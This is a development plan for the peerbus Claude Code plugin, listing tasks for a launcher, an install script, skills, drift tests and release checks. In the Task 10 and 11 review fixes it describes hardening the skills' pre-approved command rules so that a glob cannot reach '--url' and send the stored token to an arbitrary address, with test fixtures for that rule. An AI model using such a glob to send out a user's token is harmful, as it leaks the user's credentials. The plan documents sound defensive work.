8. **A T3 Code webhook task**: make the secret file of section 7 first (no `webhook set` yet); create the task with the harness's scheduling tool: the `signature` block `{header: "X-Peerbus-Signature", prefix: "sha256=", encoding: "hex"}` with the secret the user copies from the file into T3's secret request, the filter `body.type equals message`, `dedupe.replayKey` `{{body.delivery_id}}`, and a prompt that carries the delivery into the run with `{{body.delivery_id}}`, `{{body.message.attestation.from}}` and `{{body.text}}` between markers, because a T3 run sees only its prompt; then `webhook set` with the task URL and no `--format` (the task expects the default github format), reading the secret from the same file, and remove the directory; the broker must allow the destination.
9. **Remote MCP**, alone or with a webhook: `mcp-config remote --session NAME`, `PEERBUS_TOKEN` in the host's environment, push only through a webhook. No command prints the token: the user copies it from the `token` field of `credentials.json` in the config directory (or uses the static token they logged in with), in their own terminal or editor.
10. **Other agents**: `mcp-config codex --session NAME` into `~/.codex/config.toml`, replacing an existing `[mcp_servers.peerbus]` (its `env_vars` forwards the client settings); `mcp-config stdio --session NAME` for any MCP host; the remote MCP; the rules block of `${CLAUDE_PLUGIN_ROOT}/docs/integrations/agents-snippet.md` into the agent's `AGENTS.md`.
11. **Troubleshooting**: each launcher line and its fix; the adapter's exit-2 lines (`no broker address`, no token, a bad `PEERBUS_SSH_KEY` or `PEERBUS_ACCEPT`) and their fix; `/mcp`; `claude --debug`; `status --json` with `mode` `broker-incompatible`.

Neither skill names a harness tool by its exact name (they change); the drift test covers everything they do name.

### Skill drift check

Task 6 exposes the command table as data: `cli.Commands() []Command` (computed on each call), each with `Name`, `Verbs` (the alternatives right after the name in the usage line, `command.verbs`) and the flag names of the command and of each verb, collected by an unexported hook on `app` that sees every flag set `flagSet` builds while each command and verb runs with `-h` on a silent `app`. `TestUsageNamesEveryFlag` keeps the help honest on its own: for each command and verb the flags defined (`VisitAll`) equal the `--names` of the printed usage line.

`cmd/peerbus/skills_test.go` reads `skills/*/SKILL.md` and `docs/integrations/agents-snippet.md` (relative to the module root) and checks:

- **Invocations.** In fenced code blocks and inline code spans, an invocation starts at `sh "${CLAUDE_PLUGIN_ROOT}/scripts/peerbus"` or at the word `peerbus`, after any leading `NAME=value` assignments, and runs to the end of the line, `|`, `;`, `&&`, `)`, `#` or a redirection (`<`, `>`, `2>&1`). Words starting with `--` are flags (cut at `=`); the first other word is the command, the second the verb when the command has verbs; upper-case words, `<…>` and `${…}` are placeholders. The command, verb and flags must be in `cli.Commands()` (client commands only: the skills name no `serve`, `token`, `audit` or `adapter` flags). The message names the file and line.
- **No bare command in a skill.** In a fenced block under `skills/`, a line whose command (after assignments) is the bare word `peerbus` fails: runnable lines use the launcher. The snippet, for agents with `peerbus` on `PATH`, may use the bare word.
- **Bounded pulls.** Every invocation of `pull` that acks (no `--follow`, no `--no-ack`) carries `--limit` with a value from 1 to 5, so an agent never acks more than it sees in a tool result (`checkBoundedPulls`).
- **Bounded drains.** An instruction to call `bus_drain` (`call`, `calls`, `calling`, `called`, optionally `the`) passes its arguments in the same code span, and every `bus_drain {...}` span holds exactly `{"limit": N}` with N from 1 to 5 (`checkBoundedDrains`); naming the tool without a call verb is left alone. The usage skill and the snippet each hold such a bounded call.
- **Tools.** Every `bus_[a-z_]+` is in `mcp.ToolNames()` (a new exported list of the tool table's names).
- **Variables.** Every `PEERBUS_[A-Z0-9_]+` is, by its exact name, one the client and the adapters read (`cli.Env*`, `adapter.EnvPush`, `version.EnvServerName`, `version.EnvPluginVersion`, `version.EnvPluginID`) or one `scripts/peerbus` or `scripts/install.sh` reads (`${VAR` or `$VAR`). A prefix of a name, a rejected v1 name and a broker-only variable fail.
- **Launcher form.** Every reference to `scripts/peerbus` is the launcher form `sh "${CLAUDE_PLUGIN_ROOT}/scripts/peerbus"` (no bare path, no unbraced `$CLAUDE_PLUGIN_ROOT`, never without `sh`).
- **allowed-tools.** Every entry of a skill's `allowed-tools` is a `Bash(...)` rule that starts with the launcher form and nothing in front, whose words pass the invocation checks (`*` is a placeholder) and whose command is one of `status`, `peers`, `topic list`, `message get`, `verify`. An empty value and a YAML flow list, list or block form (`[`, `|`, `>` first) are refused. A rule with a glob anywhere (`*`) is refused for a command or verb that defines any flag outside `json`, `all` and `session` (taken from `cli.Commands()`, so a future `--url` on `peers` or `message get` fails the test); such a command is pre-approved only as an exact line.
- **Files.** Every `${CLAUDE_PLUGIN_ROOT}/<path>` exists under the root.
- **Frontmatter.** Opens on line 1; every line up to the closing `---` is a one-line `key: value` (no indented line, no list item, no line without a key, no empty value, no block scalar `|` or `>`), which keeps every value where the line checks read it (an `allowed-tools:` followed by a YAML list on the lines below would skip every allowed-tools guard); `name` equals the directory; `description` is a double-quoted string that `strconv.Unquote` accepts, under 1,536 characters; no other value is an unquoted scalar holding `: ` or ` #`.

### One version and the release check

- `plugin.json` holds the version. `TestManifestsAgree` (`internal/claudeplugin`): it parses as `MAJOR.MINOR.PATCH`; `plugin.json` has exactly one line matching the launcher's `sed` pattern and it yields the JSON value; `marketplace.json` has no top-level `version`, exactly one entry named `peerbus` with the `github` source of `nnemirovsky/peerbus` and `ref` = `v` + the version.
- `release.yml` and `docker.yml` run `go run ./internal/claudeplugin/gen -check-tag "$GITHUB_REF_NAME"` before building (docker gains `actions/setup-go`), so a tag that is not `v<plugin version>`, a marketplace `ref` that differs, or a tag on a commit with stale rendered files, publishes nothing.
- goreleaser already stamps `internal/version.Version` from the tag; with the check, binary version = tag = plugin version = marketplace `ref`.
- A `0.0.0-dev` binary is "dev" everywhere: the launcher runs it with a note, `status` reports `dev` states and no problem.
- **Release procedure** (CONTRIBUTING.md): (1) on a branch set `version` in `.claude-plugin/plugin.json` and the entry's `ref` in `.claude-plugin/marketplace.json` to `vX.Y.Z`, run `go generate ./...`, commit `chore(release): X.Y.Z`, merge; (2) tag that commit `vX.Y.Z` right away and push the tag (until then a new install cannot fetch the `ref`, and a user who updates gets a launcher that refuses until the release assets exist); (3) users run `claude plugin marketplace update peerbus`, `claude plugin update peerbus@peerbus`, then `/peerbus:peerbus-setup`. Release tags are never moved. `claude plugin tag` is not used (its `peerbus--vX.Y.Z` tags do not start the release).

## What Goes Where

- **Implementation Steps**: code, scripts, skills, manifests, tests and docs in this repository.
- **Post-Completion**: the interactive channel checks, the install script against the first release that has `checksums.txt`, the GitHub-sourced install, windows, Codex.

## Implementation Steps

### Task 1: Rules as data and the dev version

Commit: `refactor(framing): keep the usage rules as a list`

**Files:**
- Modify: `internal/framing/framing.go`, `internal/framing/framing_test.go`, `internal/adapter/cc.go`, `internal/adapter/generic.go`, `internal/adapter/cc_off_test.go`, `internal/broker/mcp.go`, `internal/broker/mcp_test.go`, `internal/channel/channel_test.go`, `internal/version/version.go`, `internal/version/version_test.go`

- [x] `framing.Preamble`, `framing.Rules()` (a copy) and the functions `Instructions()`, `InstructionsNoPush()`, `RemoteInstructions()` per "Canonical instructions and the generator"; every caller switched, its text unchanged
- [x] `version.Dev`, `version.IsDev`, `version.EnvPluginVersion`; `Version` defaults to `Dev`
- [x] ➕ review fix (phase 1): the instructions are constants again (named rule constants, `Rules()` returns them), `version.IsDev` is gone (`v == version.Dev`), and `TestDefaultVersionIsDev` asserts the default instead of skipping
- [x] tests: `Instructions()` equals today's literal byte for byte (the literal kept in the test); `InstructionsNoPush()` and `RemoteInstructions()` keep their suffixes; changing the slice `Rules()` returned changes nothing; every rule is one sentence ending in `.` with no newline (the skill renders one bullet each); `IsDev` table
- [x] run `go test -race -count=1 ./internal/framing/... ./internal/version/... ./internal/adapter/... ./internal/channel/... ./internal/mcp/... ./internal/broker/...` - must pass before task 2

### Task 2: Push only for the development flag, and only for the entry kind of the launch

Commit: `fix(adapter): turn push on only for the development channel flag`

**Files:**
- Modify: `internal/adapter/push.go`, `internal/adapter/push_test.go`, `e2e/push_test.go`, `cmd/peerbus/adapter.go`, `cmd/peerbus/adapter_test.go`, `CLAUDE.md`, `README.md`, `CHANNELS_SCHEMA.md`, `docs/manual-e2e-claude-channel.md`

- [x] `push.go` per "Push: the development flag only, and the entry kind of the launch": `channelFlags` = the development flag; `flagScan.channelsOnly` and its reason; `--channels` alone on a non-Claude process is looked through; `decidePush` reads `version.EnvPluginVersion` and accepts `plugin:` entries under the plugin and `server:` entries otherwise, with the reasons for the other kind; the package comment updated
- [x] `cmd/peerbus/adapter.go`: the start log adds `plugin_version` when set
- [x] docs: CLAUDE.md's push invariant ("a detected development channel flag naming this server in the form that matches the launch: `plugin:` under the plugin, `server:` otherwise"; `--channels` never turns push on) and the import graph (`version` ← `adapter`); the README push table (line 327) and its launch examples; `CHANNELS_SCHEMA.md` section 7 and `docs/manual-e2e-claude-channel.md`: what peerbus does with each flag and entry kind
- [x] tests: the `push_test.go` rows that use `--channels` as the "on" vehicle move to `--dangerously-load-development-channels`; new "off" rows: `--channels server:peerbus`, `--channels plugin:peerbus@example-org` (both with the reason), `server:peerbus` under the plugin, `plugin:peerbus@example-org` outside it, `plugin:peerbus@inline` under the plugin on, a non-Claude process with only `--channels` looked through; `PEERBUS_PUSH=1` still wins in each; `e2e/push_test.go` lines 104 and 175-177 likewise; the adapter log line with and without the variable; break the rule once (put `--channels` back) and see the rows fail
- [x] run `go test -race -count=1 ./internal/adapter/... ./cmd/peerbus/... && go test -tags e2e -race -count=1 -run 'Push' ./e2e/...` - must pass before task 3
- [x] ➕ review fix (chunk A): under the plugin the entry must be `plugin:` + `PEERBUS_PLUGIN_ID` exactly (`version.EnvPluginID`; `launch.match` in `push.go`), an entry of another marketplace is push off with its reason, an unset or malformed id is push off; `plugin_id` in the start log; rows for a typo, a fork's marketplace, `inline` against installed both ways, a missing, blank and malformed id, an id without the plugin version; e2e rows for another marketplace and a missing id; CLAUDE.md, README, `CHANNELS_SCHEMA.md` and `docs/manual-e2e-claude-channel.md` updated. The launcher side is Task 8

### Task 3: Versions in status

Commit: `feat(cli): report plugin, binary and broker versions in status`

**Files:**
- Modify: `internal/cli/status.go`, `internal/cli/status_test.go`

- [x] `statusReport.Versions` per "Versions" with the state rules and notes (`plugin` is `none|ok|dev`); `broker.mismatch` no longer set when a side is dev
- [x] human form: the three `versions:` lines, and a `mismatch:` line whenever `broker.mismatch` is set, replace `version mismatch`
- [x] tests: every state of each part (plugin none, ok, dev, and a hand-set other value read as none; binary ok/dev; broker unknown/ok/skew/dev), no `problems` entry from versions, `mismatch` for protocol and for non-dev versions only, the human lines including the `mismatch:` line of a broker that answers `info` with another protocol version
- [x] run `go test -race -count=1 ./internal/cli/...` - must pass before task 4

### Task 4: Mode, push health and pins in status

Commit: `feat(cli): report the receive mode, push health and pins in status`

**Files:**
- Modify: `internal/cli/status.go`, `internal/cli/status_test.go`
- Create: `internal/cli/statusmode.go`, `internal/cli/statusmode_test.go`

- [x] the classified errors per "Classified errors": `broker.incompatible` in `statusBroker`, `identity.refused` and `identity.check_failed` in `statusIdentity`, `session.lookup_failed` in `statusSession` and `statusWebhook`
- [x] `modeOf(report) string` per the mode table; `mode` in the report; the plugin hint in `session.error`
- [x] the webhook health line; `signing.pins` from `pins.json` for the resolved broker and its human line
- [x] tests: the mode table row by row from constructed reports (each of the nine values, first match wins, a `WhoAmI` timeout and a failed `SessionList` read `broker-unreachable` not `setup-needed` or `no-session`, a refused token reads `setup-needed`, a protocol mismatch and an `info` 404 read `broker-incompatible`, an inactive and a disabled webhook read as no sink); `TestStatusJSONContract`: a filled report encodes every path of "The `--json` contract" (renaming one fails), and an empty report leaves out only allowed paths; the human webhook line with every part and with empty parts left out; pins none, one login, several, a corrupt `pins.json` as a problem; an end-to-end `status --json` against the package's test broker for `pull`, `follow` (a follower attached), `webhook`, `cc-drain` (`PEERBUS_PLUGIN_VERSION` through `Env.Getenv`) and `setup-needed` with a revoked token
- [x] run `go test -race -count=1 ./internal/cli/...` - must pass before task 5

### Task 5: mcp-config

Commit: `feat(cli): print the mcp server config for a host`

**Files:**
- Create: `internal/cli/mcpconfig.go`, `internal/cli/mcpconfig_test.go`, `internal/cli/testdata/mcp-config/*.golden`
- Modify: `internal/cli/cli.go` (the command table, the `Env` hooks for the executable and the `PATH` lookup), `internal/cli/cli_test.go`

- [x] `peerbus mcp-config claude|codex|stdio|remote [--session NAME] [--name NAME]` per "`peerbus mcp-config`": absolute command path with the `LookPath` same-file preference, session resolution and validation, `PEERBUS_SERVER_NAME` for another `--name` (claude), the stderr note (claude), TOML escaping and `env_vars` from `cli.forwardedEnv` (codex), `${PEERBUS_TOKEN}` reference and the resolved broker URL plus `/mcp` (remote), no token and no `PEERBUS_PUSH` ever
- [x] tests: one golden per host with and without a session (bytes, LF); a windows-style path in the codex output; the `LookPath` result used only when it is the same file; the claude note on stderr and stdout clean; exit 2 for an unknown host, a missing session for codex/stdio/remote, an invalid session, a `--name` outside `[A-Za-z0-9_-]{1,64}`, remote without a broker; the outputs parse (JSON, and TOML by a minimal check of the four keys); every `PEERBUS_` name of `forwardedEnv` is a variable the client reads; no output contains the stored token or a value of a forwarded variable; `PEERBUS_PUSH` appears in none
- [x] run `go test -race -count=1 ./internal/cli/...` - must pass before task 6
- [x] ➕ review fix (phase 4): `remote` builds its `url` with `client.Endpoint` (shared with `client.endpoint`): `/mcp` under the broker's path, query and fragment dropped, exit 2 for an address that is no http or https URL with a host; `TestMCPConfigRemoteURL` rows with a query, a fragment and both, `TestMCPConfigRefusals` rows for no scheme, another scheme, no host and no URL, `TestEndpoint` in `internal/client`

### Task 6: Commands as data and honest usage lines (chunk A gate)

Commit: `feat(cli): expose the command table and check each usage line against its flags`

**Files:**
- Modify: `internal/cli/cli.go`, `internal/cli/cli_test.go` and the usage strings found wrong

- [x] the `verbs` field of the table; the unexported hook on `app` that sees every flag set `flagSet` builds; `cli.Commands()` per "Skill drift check"
- [x] `TestUsageNamesEveryFlag`; fix the usage lines it reports (`login` `--github-api-url` at least); `peerbus --help` reflects them
- [x] tests: `Commands()` holds every client command with its verbs and flags (`status` has `--session`, `mcp-config` has `--name`); the verbs equal the usage line's alternatives; the usage check fails when a flag is added without its usage (break one usage line once and see it fail)
- [x] **chunk A gate**: `gofumpt -l .`, `go vet -tags e2e ./...`, `GOTOOLCHAIN=go1.26.0 golangci-lint run ./...`, `go test -race -count=1 ./...`, `make e2e`, `make cross` - must pass before task 7
- [x] ➕ review fix (phase 1): the verbs come from the usage line (`command.verbs`), not a field kept in step by a test; `Commands()` is not cached; `peers` takes `--session`; `mcp-config` JSON is written by `encoding/json` (goldens regenerated)

### Task 7: Manifests and the tag check

Commit: `feat(plugin): add the plugin and marketplace manifests and the release tag check`

**Files:**
- Create: `.claude-plugin/plugin.json`, `.claude-plugin/marketplace.json`, `.claude-plugin/mcp.json`, `internal/claudeplugin/manifest.go`, `internal/claudeplugin/manifest_test.go`, `internal/claudeplugin/gen/main.go`, `internal/claudeplugin/gen/main_test.go`
- Modify: `.gitattributes`

- [x] the manifests per "Manifests" (the marketplace entry's `github` source with `ref` `v0.4.0`, the static `mcp.json`); `ReadManifests`; `CheckTag` without the rendered-files part (Task 10 adds it); `gen` with `run` and `-check-tag`
- [x] `.gitattributes` LF rules per "File layout"
- [x] tests: `TestManifestsAgree` (also: exactly one line matches the launcher's `name` pattern and yields the JSON `name`); `TestMCPConfig` (server key `peerbus`, `command` `sh`, `args` exact, no `env` block, no `PEERBUS_PUSH` anywhere); `CheckTag` with the right tag, a wrong tag, a tag without `v`, a marketplace `ref` that differs, a `./` source; `run` exit codes for `-check-tag` right and wrong and a bad flag
- [x] run `go test -race -count=1 ./internal/claudeplugin/...` - must pass before task 8

### Task 8: The launcher

Commit: `feat(plugin): start the cc adapter through a launcher that checks the binary`

**Files:**
- Create: `scripts/peerbus` (mode 100755), `internal/claudeplugin/launcher_test.go`, `e2e/plugin_test.go`
- Modify: `e2e/harness_test.go` (helpers for the repo root, if needed)

- [x] `scripts/peerbus` per "Launcher": version from `plugin.json`, the plugin id per step 1b (exported as `PEERBUS_PLUGIN_ID`, or unset when it cannot be told), the binary search order (install dirs before `PATH`), the version check, the table's lines and exits, `exec` with `PEERBUS_PLUGIN_VERSION` exported, nothing on stdout
- [x] unit tests in `launcher_test.go` (skipped on windows with the reason; run on the ubuntu and macos runners), a fake binary being a script that answers `--version` with a chosen version and otherwise records its arguments and `PEERBUS_PLUGIN_VERSION`, the launcher run from a temp plugin root holding a copy of the script and a `plugin.json`: `sh -n` passes; matching version (exec, arguments and variable passed, empty stderr); other version (exit 1, one line naming both versions and `/peerbus:peerbus-setup`, fake not run); `0.0.0-dev` (the note, then exec); no binary (`PATH` without one, `HOME` empty); `~/.local/bin`; `PEERBUS_INSTALL_DIR`; a stale binary first on `PATH` and the right one in `~/.local/bin` (the right one runs); `PEERBUS_BIN` beats the install dirs; `PEERBUS_BIN` not executable; garbage `--version`; an inherited `PEERBUS_PLUGIN_VERSION` replaced by the `plugin.json` value; no version line; stdout empty in every failure. The plugin id (the fake records whether `PEERBUS_PLUGIN_ID` is set and its value; the temp plugin root is placed at the path each case needs): a root at `<tmp>/.claude/plugins/cache/peerbus/peerbus/0.4.0` with `CLAUDE_PLUGIN_ROOT` naming it gives `peerbus@peerbus`, also with a trailing slash on `CLAUDE_PLUGIN_ROOT`; a fork's marketplace (`cache/example-org/peerbus/0.4.0`) gives `peerbus@example-org`; a commit-hash version segment; another config dir (`<tmp>/cc/plugins/cache/peerbus/peerbus/0.4.0`); a working-tree root with `CLAUDE_PLUGIN_DATA=<tmp>/plugins/data/peerbus-inline` gives `peerbus@inline`, also with a trailing slash; no id (variable unset in the fake, nothing on stderr from it, the exec still happens) for: `CLAUDE_PLUGIN_ROOT` unset, `CLAUDE_PLUGIN_ROOT` naming another directory than the launcher's root (a cache-shaped one included), a working tree with `CLAUDE_PLUGIN_DATA` of `peerbus-example-org` or unset, a cache path whose plugin segment is not the `plugin.json` name (`cache/peerbus/other/0.4.0`), a path with `plugins/cache` but too few segments, a marketplace segment holding `@` or a space, a `plugin.json` without a `name` line; an inherited `PEERBUS_PLUGIN_ID` replaced by the derived id and removed when none is derived
- [x] e2e, the plugin id end to end: the adapter started through the launcher from a temp root at `<tmp>/plugins/cache/peerbus/peerbus/0.4.0` (with `CLAUDE_PLUGIN_ROOT` naming it), under the `chainhelper` stand-in for Claude Code (the launcher `exec`s, so the tree is the one `TestPushDetectedFromChannelFlag` sees): `--dangerously-load-development-channels plugin:peerbus@peerbus` pushes and the start log carries `plugin_id=peerbus@peerbus`; `plugin:peerbus@example-org` drains with the "another marketplace" reason
- [x] e2e, real binary behind the launcher (`PEERBUS_BIN` = the suite's binary, dev): `status --json` reports `versions.plugin.version` = the `plugin.json` version, `versions.plugin.state` `dev`, `mode` `setup-needed`; `adapter --adapter=cc` with `PEERBUS_PUSH=0` against the suite's broker serves MCP to the `mcptest` host (`initialize`, then `bus_peers` returns `self`)
- [x] run `go test -race -count=1 -run 'TestLauncher' ./internal/claudeplugin/... && go test -tags e2e -race -count=1 -run 'TestPlugin' ./e2e/...` - must pass before task 9
- [x] ➕ review fix (phase 1): the `--version` probe gets `</dev/null`; the not-installed line names `PEERBUS_INSTALL_DIR` when set; tests: the fake records each argument in brackets (a space, an empty argument and a glob pass through), `PEERBUS_INSTALL_DIR` before `~/.local/bin`, a relative `PATH` entry ignored, the probe leaves stdin to the binary, unresolved, symlinked (root, launcher path, config dir) and space-holding roots, the subtest's own `t` in the closures
- [x] ➕ review fix (phase 1c): a relative `PEERBUS_BIN` or `PEERBUS_INSTALL_DIR` is refused with its own line (tests: each run from a directory holding `rel/peerbus`, which never runs, nor the one in `~/.local/bin`)
- [x] ➕ review fix (phase 1d): both checks go through `is_abs`, which also takes a drive-letter or UNC path when `uname -s` names a Windows sh (Git for Windows, MSYS2, Cygwin), so `PEERBUS_BIN=C:\tools\peerbus.exe` works there; tests: `TestIsAbs` (not skipped on windows) runs the function alone under a stand-in `uname` for `/x`, `C:\x`, `c:/x`, `\\server\share\x`, `rel`, `./rel`, `~/rel` and more; a launcher run with a fake windows `uname` takes the drive-letter and UNC forms, and without it refuses them and never runs the file of that name in the current directory

### Task 9: The install script

Commit: `feat(plugin): install the release binary of the plugin version with a checked download`

**Files:**
- Create: `scripts/install.sh` (mode 100755), `internal/claudeplugin/install_test.go`

- [x] `scripts/install.sh` per "Install script"
- [x] tests (skipped on windows with the reason; skipped when `curl` is not on `PATH`), against an `httptest` release server that records requests, with a fake `uname` first on `PATH` and a fake asset (a script printing `peerbus <version>`): `sh -n` passes; linux/x86_64 installs `peerbus_linux_amd64`; darwin/arm64 and linux/aarch64 pick `arm64`; `MINGW64_NT-10.0` and `armv7l` refused with exit 1; checksum mismatch (nothing installed, an existing binary untouched); no entry for the asset; `checksums.txt` 404; asset 404; an asset reporting another version refused; dev, empty and `1.2` and `1.2.3/../x` versions exit 2 with no request made; a non-loopback `http://` base URL exits 2 with no request made; `PEERBUS_INSTALL_DIR` used without `--dir`; an existing binary replaced; the default version read from `plugin.json`; the shadowing note when another `peerbus` is first on `PATH`; no `.peerbus-install.*` directory left after success or failure
- [x] run `go test -race -count=1 -run 'TestInstall' ./internal/claudeplugin/...` - must pass before task 10
- [x] ➕ review fix (phase 1): `--dir` made absolute; the notes say which binary the launcher and a shell run (step 10); the trap exits on a signal; one flat flag `case` and an empty `--version` reads `plugin.json`; the version check is two `case`s. Tests: the only `PATH` entry is a fake bin with links to the tools (a missing tool skips), shasum alone, neither sum tool, no curl, https with a redirect to another host (`httptest.NewTLSServer`, `CURL_CA_BUNDLE`), a redirect to http refused, HOME unset without `--dir`, an upper-case sum, relative, trailing-slash and space-holding `--dir`, each note checked against what the launcher then runs, and an install followed by the launcher with the defaults
- [x] ➕ review fix (phase 1c): a relative `PEERBUS_INSTALL_DIR` exits 2 before any request, with or without `--dir`; a relative `PEERBUS_BIN` gets the refusal note (tests for both)
- [x] ➕ review fix (phase 1d): the script carries the launcher's `is_abs` (`TestIsAbs` checks that the two are the same text), so a drive-letter `PEERBUS_INSTALL_DIR` under a windows `uname` reaches the platform refusal (exit 1) instead of a usage error

### Task 10: The skills, the agents snippet and the generator

Commit: `feat(plugin): add the peerbus usage and setup skills`

**Files:**
- Create: `skills/peerbus/SKILL.md`, `skills/peerbus-setup/SKILL.md`, `internal/claudeplugin/agents-snippet.md.tmpl`, `docs/integrations/agents-snippet.md` (rendered), `internal/claudeplugin/doc.go`, `internal/claudeplugin/render.go`, `internal/claudeplugin/render_test.go`
- Modify: `internal/claudeplugin/manifest.go` (`CheckTag` gains `Check`), `internal/claudeplugin/gen/main.go` (write mode), `internal/claudeplugin/gen/main_test.go`, `Makefile` (`generate`, in `help` too)

- [x] the two skills per "Skills" (frontmatter exactly as given there; runnable commands in full launcher form with the session prefix; the usage skill at most about 110 lines with the rules markers; the setup skill in the first-run order with one Reconnect; the one webhook-secret flow; neither names a harness tool, a company, a host or a person)
- [x] the snippet template (preamble, rules, how to receive with the generic adapter's `bus_drain` or a bounded `peerbus pull --json --limit 20` run again while it prints a full page, `peerbus status --json`); `Targets`, `Write`, `Check` and the marker-region renderer; the `go:generate` line; `gen` writes without `-check-tag`; `make generate`; `go generate ./...`
- [x] tests: `TestRenderedFilesAreCurrent` (the drift test over the real tree, failing with "run go generate ./internal/claudeplugin"); the marker renderer on fixtures (replace, idempotent, missing begin, missing end, end before begin, text outside the markers untouched); the rendered skill region holds one bullet per `framing.Rules()` entry in order; the snippet holds the preamble and every rule; `CheckTag` with a stale file; `run` write mode on a temp tree
- [x] run `go generate ./... && go test -race -count=1 ./internal/claudeplugin/...` - must pass before task 11
- [x] ➕ review fix (phase 1): `allowed-tools` without assignment globs (read-only calls with `--session`); a `peerbus plugin: note:` line is not a setup cue; no `follow`/`pull` branch, and with no `bus_*` tools `cc-drain` reads with the bounded pull of `session.name`; `--limit 5`; setup: `login --finish --wait 90s`, the token pasted then Ctrl-D, an absolute `PEERBUS_BIN` and a relaunch, `sh` on Windows, the `webhook` commands with the session, where the remote MCP token comes from; the snippet passes the session and never pulls beside `bus_drain`. The renderer has no `Targets` error path and no dead branches
- [x] ➕ review fix (revmux 11-impl4): the stdio `bus_drain` takes an optional `limit` (`mcp.Drainer.Drain(ctx, limit)`, the generic bus caps its records at the smaller of it and its own bound); the usage skill's `cc-drain` branch and the snippet call `bus_drain {"limit": 5}`, again while it returns `more`, and say the limit counts messages, each at most the broker's message size; the setup skill describes the drain without a call; README and `generic-adapter.md` name the argument
- [x] ➕ review fix (phase 1b): `status` pre-approved only as the exact `status --json` (a glob after `--session` also matched `--url`, which sends `PEERBUS_TOKEN` to any address); the skill runs it from the project directory, checks `session.name` against `self`, and runs the prompted `status --json --session <session>` when they differ; the guide notes the env-token limit

### Task 11: Skills name only what exists (chunk B gate)

Commit: `test(plugin): check that the skills name only commands, flags, tools and variables that exist`

**Files:**
- Create: `cmd/peerbus/skills_test.go`
- Modify: `internal/mcp/tools.go` (`ToolNames`), `internal/mcp/core_test.go`

- [x] `mcp.ToolNames()`; the checks of "Skill drift check" over both skills and the snippet, against `cli.Commands()`
- [x] tests: the extractor on fixtures (fenced block, inline span, a pipe, `&&`, a redirection, a trailing comment, `--flag=value`, placeholders, a leading `PEERBUS_SESSION=<session>`, the `sh "${CLAUDE_PLUGIN_ROOT}/scripts/peerbus"` form); each check fails on a fixture with an unknown command, verb, flag, tool, variable and file, a bare `peerbus` line in a skill's fenced block, and an unquoted description holding `: ` (break each once); the real files pass
- [x] **chunk B gate**: `gofumpt -l .`, `go vet -tags e2e ./...`, `GOTOOLCHAIN=go1.26.0 golangci-lint run ./...`, `go test -race -count=1 ./...`, `make e2e`, `make cross` - must pass before task 12
- [x] ➕ review fix (phase 1): `allowed-tools` parsed as invocations (launcher form, nothing in front, read-only commands); every `scripts/peerbus` reference in launcher form; variables by exact name from the client's constants and the scripts; pulls bounded at 5; the status paths the skills name checked against a filled report (`internal/cli`); the two secret recipes run under sh and parse with `webhook.ParseSecret`
- [x] ➕ review fix (phase 1b): a rule with a glob is refused for a command whose flags (`cli.Commands()`) go beyond `json`, `all` and `session`; fixtures for the `status --json --session *` attack rule, a glob mid-rule and inside a word
- [x] ➕ review fix (revmux 11-impl4): `checkBoundedDrains` (a call of `bus_drain` needs `{"limit": 1..5}` in the same code span; fixtures for a bare call, a call of the tool, no code span, empty arguments, too large, zero, a string, another member, not JSON, and the mentions that are no call), the usage skill and the snippet must hold a bounded call; `maxPull` became `maxRead`; the `readOnly` comment says `message get` and `verify` may rewrite `keys-cache.json`
- [x] ➕ review fix (phase 1c): the frontmatter is one-line `key: value` lines only and `allowed-tools` refuses an empty value and a list or block form (fixtures: the YAML list carrying `status *`, a flow list, a block scalar, an indented line, an empty value)

### Task 12: The release check

Commit: `ci(release): refuse a tag that differs from the plugin version`

**Files:**
- Modify: `.github/workflows/release.yml`, `.github/workflows/docker.yml`, `CONTRIBUTING.md`

- [x] the `-check-tag` step before goreleaser and before the image build (docker gains `actions/setup-go` with `go-version-file: go.mod`)
- [x] CONTRIBUTING: `go generate ./...` (or `make generate`) before a PR, with the drift test as the check; the release procedure of "One version and the release check" (version and `ref` together, tag right away, tags never moved); local plugin development with `claude --plugin-dir <checkout>`
- [x] tests: `go run ./internal/claudeplugin/gen -check-tag v0.4.0` passes and `-check-tag v0.4.1` fails locally (the `run` tests cover the logic); `goreleaser check` if installed, else the `release-config` job covers it (goreleaser not installed here: the release-config job covers it)
- [x] run `go run ./internal/claudeplugin/gen -root . -check-tag "v$(sed -n 's/^  "version": "\([^"]*\)",$/\1/p' .claude-plugin/plugin.json)" && go test -race -count=1 ./internal/claudeplugin/...` - must pass before task 13

### Task 13: Documentation

Commit: `docs: document the plugin, the skills and mcp-config`

**Files:**
- Create: `docs/integrations/claude-plugin.md`
- Modify: `README.md`, `CLAUDE.md`, `SECURITY.md`, `CHANNELS_SCHEMA.md`, `docs/manual-e2e-claude-channel.md`, `docs/integrations/cli.md`, `docs/integrations/generic-adapter.md`, `docs/integrations/remote-mcp.md`, `docs/integrations/webhooks.md`, `docs/integrations/hermes-drain-skill.md`

- [x] README **Install**: the plugin first (`claude plugin marketplace add nnemirovsky/peerbus`, `claude plugin install peerbus@peerbus` with the user or project scope choice, then `/peerbus:peerbus-setup` installs the binary, logs in and binds a session), then the binary (the install script by hand, the manual download with `checksums.txt`, windows steps, `go install` (a dev build: the plugin runs it with a note), `make build`), then other agents (`peerbus mcp-config`, the snippet); "Wire an adapter" points plugin users at the plugin and keeps the hand-written `.mcp.json` for others, never both; **Known limits**: `PEERBUS_PUSH=1` on a launch reaches every `claude -p` started inside and those lose their pushes; `--channels` from this marketplace drains (an allowlisting organization adds `PEERBUS_PUSH=1`); the plugin's launcher needs `sh`; a plugin update needs the matching binary (the server fails until the setup skill installs it, and new sessions skip it for 15 minutes); a minted session is deleted at exit with what it held
- [x] `docs/integrations/claude-plugin.md`: install and scope, duplicates with a `.mcp.json` server, the launcher table, push under the plugin (the entry is `plugin:<plugin>@<marketplace>` of the installed copy exactly; how the launcher derives the id; no id means drain), sessions (stable binding, the minted fallback and its loss window), the failure effect (launcher and adapter lines), the first-run order, the skills and their `allowed-tools`, updating, local development (`claude --plugin-dir <checkout>`, `make build`, `PEERBUS_BIN`, the dev note, the gitignored `bin/` on the Bash `PATH`, `plugin:peerbus@inline` for the development flag)
- [x] `cli.md`: `status` `mode`, the classified errors, `versions`, the `mismatch:` line, the webhook line, `pins`, the `--json` contract and the absent-field rule; `mcp-config`. `generic-adapter.md`: `mcp-config codex|stdio` and Codex's `env_vars`. `remote-mcp.md`: `mcp-config remote`. `webhooks.md` and `hermes-drain-skill.md`: pointers to the setup skill and the snippet
